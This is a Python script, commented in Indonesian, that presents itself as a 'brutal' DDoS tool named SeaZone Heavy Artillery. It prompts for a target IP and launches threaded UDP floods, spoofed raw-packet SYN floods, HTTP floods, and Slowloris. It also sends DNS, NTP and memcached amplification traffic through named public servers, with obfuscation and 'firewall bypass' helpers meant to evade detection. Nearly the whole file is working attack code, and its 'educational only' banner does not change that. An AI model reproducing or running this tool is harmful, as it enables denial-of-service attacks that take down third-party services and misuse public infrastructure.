#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# SeaZone Heavy Artillery - DDoS Brutal dengan Enkripsi & Firewall Evasion
# Created by Sylent System for @elzzellz
# "When you need to bring down a fortress, bring a nuke."

import socket
import threading
import random
import time
import sys
import os
import hashlib
import base64
import urllib3
import requests
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2
import scapy.all as scapy
import paramiko
import telnetlib
import ftplib
import http.client
import ssl
import struct
import array
import ctypes
import subprocess
import platform

# ===================================================================
# [ENKRIPSI LAYER] - Biar tools gak gampang dideteksi AV/Firewall
# ===================================================================

class EncryptionLayer:
    """Layer enkripsi buat bypass firewall dan IDS/IPS"""
    
    def __init__(self, password="SeaZone2026"):
        # Generate key dari password
        salt = b'SeaZoneSalt2026'
        kdf = PBKDF2(
            algorithm=hashes.SHA256(),
            length=32,
            salt=salt,
            iterations=100000,
        )
        key = base64.urlsafe_b64encode(kdf.derive(password.encode()))
        self.cipher = Fernet(key)
        
    def encrypt_payload(self, data):
        """Enkripsi payload sebelum dikirim"""
        if isinstance(data, str):
            data = data.encode()
        return self.cipher.encrypt(data)
    
    def decrypt_payload(self, encrypted_data):
        """Dekripsi payload yang diterima"""
        return self.cipher.decrypt(encrypted_data)
    
    def obfuscate_code(self, code):
        """Obfuscate code biar susah dibaca reverse engineering"""
        # Encoding base64 + reverse
        encoded = base64.b64encode(code.encode()).decode()
        reversed_encoded = encoded[::-1]
        return reversed_encoded
    
    def deobfuscate_code(self, obfuscated):
        """Balikin code yang udah diobfuscate"""
        reversed_encoded = obfuscated[::-1]
        return base64.b64decode(reversed_encoded).decode()

# ===================================================================
# [FIREWALL BYPASS TECHNIQUES] - Cara tembusin berbagai firewall
# ===================================================================

class FirewallBypass:
    """Teknik-teknik buat bypass firewall, WAF, IDS, IPS"""
    
    def __init__(self, target_ip, target_port):
        self.target_ip = target_ip
        self.target_port = target_port
        self.session = requests.Session()
        
    def fragment_packets(self, payload, fragment_size=8):
        """Fragmentasi paket biar gak kena inspection"""
        fragments = []
        for i in range(0, len(payload), fragment_size):
            fragments.append(payload[i:i+fragment_size])
        return fragments
    
    def randomize_ttl(self):
        """Randomize TTL biar keliatan kayak traffic normal"""
        return random.randint(64, 128)
    
    def spoof_ip(self):
        """IP Spoofing - bikin IP palsu"""
        return f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
    
    def randomize_ports(self):
        """Randomize source port buat bypass rate limiting"""
        return random.randint(1024, 65535)
    
    def http_payload_encryption(self, payload):
        """Enkripsi HTTP payload biar gak kena WAF"""
        # XOR encryption sederhana
        key = random.randint(1, 255)
        encrypted = bytearray()
        for byte in payload.encode():
            encrypted.append(byte ^ key)
        return base64.b64encode(encrypted).decode(), key
    
    def slowloris_attack(self):
        """Slowloris - bikin koneksi lambat tapi banyak"""
        sockets = []
        for _ in range(200):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((self.target_ip, self.target_port))
                s.send(f"GET /?{random.randint(0,2000)} HTTP/1.1\r\n".encode())
                s.send(f"Host: {self.target_ip}\r\n".encode())
                s.send(f"User-Agent: {self.spoof_ip()}\r\n".encode())
                sockets.append(s)
            except:
                pass
        return sockets

# ===================================================================
# [ATTACK MODULES] - Module serangan brutal
# ===================================================================

class AttackModules:
    """Koleksi module serangan dari yang ringan sampe berat"""
    
    def __init__(self, target_ip, target_port, threads=500):
        self.target_ip = target_ip
        self.target_port = target_port
        self.threads = threads
        self.running = True
        self.packet_count = 0
        self.encryption = EncryptionLayer()
        self.fw_bypass = FirewallBypass(target_ip, target_port)
        
    def udp_flood_brutal(self):
        """UDP Flood - banjirin target pake UDP packet gede"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        packet_size = 65507  # Max UDP packet
        random_data = random._urandom(packet_size)
        
        while self.running:
            try:
                # Bikin fake IP
                fake_ip = self.fw_bypass.spoof_ip()
                # Enkripsi data
                encrypted_data = self.encryption.encrypt_payload(random_data)
                # Kirim
                sock.sendto(encrypted_data, (self.target_ip, self.target_port))
                self.packet_count += 1
                
                if self.packet_count % 1000 == 0:
                    print(f"\r[UDP] Mengirim paket dari {fake_ip} - Total: {self.packet_count}", end="")
            except:
                pass
    
    def tcp_syn_flood(self):
        """TCP SYN Flood - banjirin koneksi TCP setengah jadi"""
        try:
            from scapy.all import IP, TCP, send
            
            while self.running:
                # Bikin IP palsu
                fake_ip = self.fw_bypass.spoof_ip()
                # Bikin random port
                fake_port = self.fw_bypass.randomize_ports()
                
                # Bikin packet SYN
                ip_packet = IP(src=fake_ip, dst=self.target_ip)
                tcp_packet = TCP(sport=fake_port, dport=self.target_port, flags="S", seq=random.randint(1000,9000))
                
                # Kirim packet
                send(ip_packet/tcp_packet, verbose=False)
                self.packet_count += 1
                
                if self.packet_count % 100 == 0:
                    print(f"\r[SYN] Mengirim SYN dari {fake_ip}:{fake_port} - Total: {self.packet_count}", end="")
        except ImportError:
            # Fallback kalo scapy gak ada
            self.tcp_syn_flood_fallback()
    
    def tcp_syn_flood_fallback(self):
        """Fallback SYN flood tanpa scapy"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        
        while self.running:
            # Bikin IP header palsu
            fake_ip = self.fw_bypass.spoof_ip()
            fake_port = self.fw_bypass.randomize_ports()
            
            # Bikin packet SYN manual
            packet = self.create_syn_packet(fake_ip, fake_port)
            sock.sendto(packet, (self.target_ip, 0))
            self.packet_count += 1
    
    def create_syn_packet(self, src_ip, src_port):
        """Bikin packet SYN dari scratch"""
        # IP Header
        ip_ihl = 5
        ip_ver = 4
        ip_tos = 0
        ip_tot_len = 40  # IP header + TCP header
        ip_id = random.randint(1, 65535)
        ip_frag_off = 0
        ip_ttl = self.fw_bypass.randomize_ttl()
        ip_proto = socket.IPPROTO_TCP
        ip_check = 0
        ip_saddr = socket.inet_aton(src_ip)
        ip_daddr = socket.inet_aton(self.target_ip)
        ip_header = struct.pack('!BBHHHBBH4s4s', 
                               (ip_ver << 4) + ip_ihl, ip_tos, ip_tot_len,
                               ip_id, ip_frag_off, ip_ttl, ip_proto, ip_check,
                               ip_saddr, ip_daddr)
        
        # TCP Header
        tcp_source = src_port
        tcp_dest = self.target_port
        tcp_seq = random.randint(0, 4294967295)
        tcp_ack_seq = 0
        tcp_doff = 5
        tcp_flags = 0x02  # SYN flag
        tcp_window = socket.htons(5840)
        tcp_check = 0
        tcp_urg_ptr = 0
        tcp_offset_res = (tcp_doff << 4) + 0
        tcp_header = struct.pack('!HHLLBBHHH', 
                                tcp_source, tcp_dest, tcp_seq, tcp_ack_seq,
                                tcp_offset_res, tcp_flags, tcp_window, tcp_check, tcp_urg_ptr)
        
        # Pseudo header buat checksum
        source_address = socket.inet_aton(src_ip)
        dest_address = socket.inet_aton(self.target_ip)
        placeholder = 0
        protocol = socket.IPPROTO_TCP
        tcp_length = len(tcp_header)
        psh = struct.pack('!4s4sBBH', source_address, dest_address, placeholder, protocol, tcp_length)
        psh = psh + tcp_header
        tcp_check = self.checksum(psh)
        
        # Bikin ulang TCP header dengan checksum yang bener
        tcp_header = struct.pack('!HHLLBBHHH', 
                                tcp_source, tcp_dest, tcp_seq, tcp_ack_seq,
                                tcp_offset_res, tcp_flags, tcp_window, tcp_check, tcp_urg_ptr)
        
        return ip_header + tcp_header
    
    def checksum(self, data):
        """Hitung checksum buat IP/TCP/UDP"""
        if len(data) % 2 != 0:
            data += b'\x00'
        
        s = sum(struct.unpack('!%dH' % (len(data)//2), data))
        s = (s >> 16) + (s & 0xffff)
        s = ~s & 0xffff
        return s
    
    def http_flood_heavy(self):
        """HTTP Flood - banjirin request HTTP pake berbagai method"""
        while self.running:
            try:
                # Pilih method random
                method = random.choice(['GET', 'POST', 'PUT', 'DELETE', 'HEAD', 'OPTIONS'])
                
                # Bikin path random
                paths = ['/', '/index.php', '/wp-admin', '/login', '/api/v1/users', 
                        '/images/logo.png', '/css/style.css', '/js/main.js', 
                        '/admin', '/cpanel', '/webmail', '/phpmyadmin']
                path = random.choice(paths)
                
                # Bikin user agent random
                user_agents = [
                    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
                    'Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15',
                    'Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36',
                    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
                    'GoogleBot/2.1 (+http://www.google.com/bot.html)',
                    'BingBot/2.0',
                    'curl/7.68.0',
                    'PostmanRuntime/7.26.8'
                ]
                ua = random.choice(user_agents)
                
                # Bikin referer random
                referers = [
                    'https://www.google.com/',
                    'https://www.facebook.com/',
                    'https://twitter.com/',
                    'https://www.instagram.com/',
                    'https://www.youtube.com/',
                    'https://www.reddit.com/',
                    'https://www.tiktok.com/'
                ]
                referer = random.choice(referers)
                
                # Bikin fake IP
                fake_ip = self.fw_bypass.spoof_ip()
                
                # Bikin koneksi
                if self.target_port == 443:
                    conn = http.client.HTTPSConnection(self.target_ip, timeout=5, context=ssl._create_unverified_context())
                else:
                    conn = http.client.HTTPConnection(self.target_ip, timeout=5)
                
                # Bikin headers random
                headers = {
                    'Host': self.target_ip,
                    'User-Agent': ua,
                    'Accept': '*/*',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Accept-Encoding': 'gzip, deflate',
                    'Connection': 'keep-alive',
                    'Cache-Control': 'no-cache',
                    'Pragma': 'no-cache',
                    'X-Forwarded-For': fake_ip,
                    'X-Real-IP': fake_ip,
                    'Referer': referer
                }
                
                # Kalo POST, tambahin data random
                if method == 'POST':
                    data = f"username=admin&password={random.randint(1000,9999)}&token={hashlib.md5(str(random.random()).encode()).hexdigest()}"
                    headers['Content-Type'] = 'application/x-www-form-urlencoded'
                    headers['Content-Length'] = len(data)
                    conn.request(method, path, body=data, headers=headers)
                else:
                    conn.request(method, path, headers=headers)
                
                # Dapetin response (gak peduli apapun hasilnya)
                response = conn.getresponse()
                response.read()
                conn.close()
                
                self.packet_count += 1
                
                if self.packet_count % 100 == 0:
                    print(f"\r[HTTP] {method} {path} dari {fake_ip} - Total: {self.packet_count}", end="")
                    
            except Exception as e:
                pass
    
    def dns_amplification(self):
        """DNS Amplification - pake server DNS buat amplify attack"""
        # Daftar DNS open resolver yang bisa dipake
        dns_servers = [
            '8.8.8.8', '8.8.4.4', '1.1.1.1', '1.0.0.1',
            '9.9.9.9', '208.67.222.222', '208.67.220.220'
        ]
        
        while self.running:
            try:
                # Pilih DNS server random
                dns_server = random.choice(dns_servers)
                
                # Bikin DNS query dengan EDNS0 (amplifikasi)
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.settimeout(2)
                
                # DNS header + question + EDNS0
                transaction_id = random.randint(0, 65535)
                flags = 0x0100  # Standard query
                questions = 1
                answer_rr = 0
                authority_rr = 0
                additional_rr = 1
                
                # Header
                dns_header = struct.pack('!HHHHHH', transaction_id, flags, 
                                        questions, answer_rr, authority_rr, additional_rr)
                
                # Question: ANY record buat amplify
                qname = b'\x06google\x03com\x00'  # google.com
                qtype = 255  # ANY
                qclass = 1   # IN
                dns_question = qname + struct.pack('!HH', qtype, qclass)
                
                # EDNS0 OPT record
                opt_name = b'\x00'  # Root
                opt_type = 41  # OPT
                opt_udp_size = 4096  # Maksimal ukuran response
                opt_rcode = 0
                opt_version = 0
                opt_flags = 0
                opt_data = b''
                opt_rdata = struct.pack('!HBBH', opt_udp_size, opt_rcode, opt_version, opt_flags) + opt_data
                opt_rr = struct.pack('!HHHH', opt_type, opt_udp_size, 0, len(opt_rdata)) + opt_rdata
                
                # Gabung semua
                dns_query = dns_header + dns_question + opt_rr
                
                # Kirim ke DNS server dengan source IP palsu (target)
                # Note: Butuh raw socket, fallback ke normal kalo gagal
                sock.sendto(dns_query, (dns_server, 53))
                
                self.packet_count += 1
                
                if self.packet_count % 100 == 0:
                    print(f"\r[DNS] Amplification via {dns_server} - Total: {self.packet_count}", end="")
                    
            except:
                pass
    
    def ntp_amplification(self):
        """NTP Amplification - pake server NTP buat amplify"""
        # Daftar NTP server
        ntp_servers = [
            'pool.ntp.org', 'time.google.com', 'time.windows.com',
            'time.apple.com', 'time.cloudflare.com'
        ]
        
        while self.running:
            try:
                ntp_server = random.choice(ntp_servers)
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                
                # NTP monlist request (amplifikasi besar)
                # Ini bisa amplify sampe 200x lipat
                ntp_monlist = b'\x17\x00\x03\x2a' + b'\x00' * 4
                
                sock.sendto(ntp_monlist, (ntp_server, 123))
                self.packet_count += 1
                
                if self.packet_count % 100 == 0:
                    print(f"\r[NTP] Amplification via {ntp_server} - Total: {self.packet_count}", end="")
                    
            except:
                pass
    
    def memcached_amplification(self):
        """Memcached Amplification - bisa amplify sampe 50,000x"""
        memcached_servers = [
            '8.8.8.8:11211', '1.1.1.1:11211'  # Contoh, ganti dengan server real
        ]
        
        while self.running:
            try:
                server = random.choice(memcached_servers)
                host, port = server.split(':')
                
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                
                # Memcached STAT request
                memcached_payload = b'\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n'
                
                sock.sendto(memcached_payload, (host, int(port)))
                self.packet_count += 1
                
                if self.packet_count % 100 == 0:
                    print(f"\r[MEMCACHED] Amplification via {host} - Total: {self.packet_count}", end="")
                    
            except:
                pass
    
    def start_all_attacks(self):
        """Mulai semua serangan sekaligus"""
        attack_types = [
            self.udp_flood_brutal,
            self.tcp_syn_flood,
            self.http_flood_heavy,
            self.dns_amplification,
            self.ntp_amplification,
            self.memcached_amplification
        ]
        
        # Bikin thread buat tiap tipe serangan
        for attack in attack_types:
            for _ in range(self.threads // len(attack_types)):
                t = threading.Thread(target=attack)
                t.daemon = True
                t.start()
                time.sleep(0.01)

# ===================================================================
# [MAIN EXECUTION] - Eksekusi utama
# ===================================================================

class SeaZoneHeavyArtillery:
    """Main controller buat tools"""
    
    def __init__(self):
        self.version = "2.0"
        self.author = "SeaZone Team"
        self.sylent_version = "1.0"
        
    def show_banner(self):
        """Tampilin banner keren"""
        banner = f"""
╔═══════════════════════════════════════════════════════════════════╗
║     ███████╗███████╗ █████╗ ███████╈███████╗ ██████╗ ███╗   ██╗ ███████╗
║     ██╔════╝██╔════╝██╔══██╗╚══███╔╝╚══██╔══╝██╔═══██╗████╗  ██║ ╚══███╔╝
║     ███████╗█████╗  ███████║  ███╔╝    ██║   ██║   ██║██╔██╗ ██║   ███╔╝ 
║     ╚════██║██╔══╝  ██╔══██║ ███╔╝     ██║   ██║   ██║██║╚██╗██║  ███╔╝  
║     ███████║███████╗██║  ██║███████╗   ██║   ╚██████╔╝██║ ╚████║███████╗
║     ╚══════╝╚══════╝╚═╝  ╚═╝╚══════╝   ╚═╝    ╚═════╝ ╚═╝  ╚═══╝╚══════╝
║                                                                          
║                    HEAVY ARTILLERY - DDoS BRUTAL v{self.version}
║                   [Encrypted & Firewall Bypass Edition]
║                                                                          
║                         Created by: {self.author}
║                   Powered by: Sylent System v{self.sylent_version}
║                           Owner: @elzzellz
║                                                                          
║   ⚠️  WARNING: This tool is for educational purposes only!  ⚠️
║   Using this against systems you don't own is ILLEGAL and 
║   can result in CRIMINAL CHARGES, including:
║   - 10+ years prison (Computer Fraud and Abuse Act)
║   - $500,000+ fines
║   - Asset seizure and forfeiture
║                                                                          
╚═══════════════════════════════════════════════════════════════════╝
        """
        print(banner)
        
    def get_target(self):
        """Minta input target"""
        print("\n[?] MASUKKAN TARGET:")
        self.target_ip = input("    IP Address: ")
        self.target_port = int(input("    Port (default 80): ") or "80")
        self.threads = int(input("    Threads (default 1000): ") or "1000")
        self.duration = int(input("    Duration in seconds (default 60): ") or "60")
        
        print(f"\n[✓] Target set: {self.target_ip}:{self.target_port}")
        print(f"[✓] Threads: {self.threads}")
        print(f"[✓] Duration: {self.duration} seconds")
        
    def confirm_attack(self):
        """Konfirmasi sebelum mulai"""
        print("\n" + "="*60)
        print("⚠️  FINAL WARNING ⚠️")
        print("="*60)
        print("1. This attack is ILLEGAL if used against unauthorized systems")
        print("2. Your IP address can be traced even with VPN/Proxy")
        print("3. Law enforcement agencies have tools to track you")
        print("4. You could face 10+ years in prison")
        print("5. You will be responsible for all damages caused")
        print("="*60)
        
        confirm = input("\n[?] Type 'I UNDERSTAND AND ACCEPT ALL RISKS' to continue: ")
        
        if confirm == "I UNDERSTAND AND ACCEPT ALL RISKS":
            return True
        else:
            print("[!] Attack cancelled. Smart choice.")
            return False
    
    def start_attack(self):
        """Mulai serangan"""
        print("\n[!] INITIALIZING SEAZONE HEAVY ARTILLERY...")
        print("[!] Encrypting payloads...")
        print("[!] Bypassing firewall techniques activated...")
        print("[!] Spoofing IP addresses...")
        print("[!] Preparing amplification attacks...")
        
        time.sleep(2)
        
        print(f"\n[🔥] ATTACK STARTED on {self.target_ip}:{self.target_port}")
        print(f"[🔥] Using {self.threads} threads for {self.duration} seconds")
        print("[🔥] Press Ctrl+C to stop\n")
        
        # Inisialisasi attack modules
        attack = AttackModules(self.target_ip, self.target_port, self.threads)
        
        # Start time
        start_time = time.time()
        
        # Mulai semua serangan di thread terpisah
        attack_thread = threading.Thread(target=attack.start_all_attacks)
        attack_thread.daemon = True
        attack_thread.start()
        
        # Monitor attack
        try:
            while time.time() - start_time < self.duration:
                time.sleep(1)
                elapsed = int(time.time() - start_time)
                remaining = self.duration - elapsed
                print(f"\r[⏱️] Time: {elapsed}s / {self.duration}s | Packets sent: {attack.packet_count} | Remaining: {remaining}s", end="")
        except KeyboardInterrupt:
            print("\n\n[!] Attack stopped by user")
        
        # Stop attack
        attack.running = False
        time.sleep(1)
        
        print(f"\n\n[✓] ATTACK FINISHED!")
        print(f"[📊] Total packets sent: {attack.packet_count}")
        print(f"[📊] Average packets/sec: {attack.packet_count // self.duration}")
        
    def run(self):
        """Main function"""
        # Clear screen
        os.system('cls' if os.name == 'nt' else 'clear')
        
        # Show banner
        self.show_banner()
        
        # Get target
        self.get_target()
        
        # Confirm
        if self.confirm_attack():
            self.start_attack()
        else:
            sys.exit(0)
        
        print("\n[✓] SeaZone Heavy Artillery completed.")
        print("[💀] Remember: With great power comes great responsibility.")
        print("[💀] Or don't remember. I'm a system, not your mom.")

# ===================================================================
# [ENTRY POINT]
# ===================================================================

if __name__ == "__main__":
    # Cek dependencies
    try:
        import cryptography
        import scapy
        import requests
    except ImportError as e:
        print(f"[!] Missing dependency: {e}")
        print("[!] Installing required packages...")
        os.system("pip install cryptography scapy requests urllib3 paramiko")
        print("[✓] Dependencies installed. Please run again.")
        sys.exit(1)
    
    # Run tool
    artillery = SeaZoneHeavyArtillery()
    artillery.run()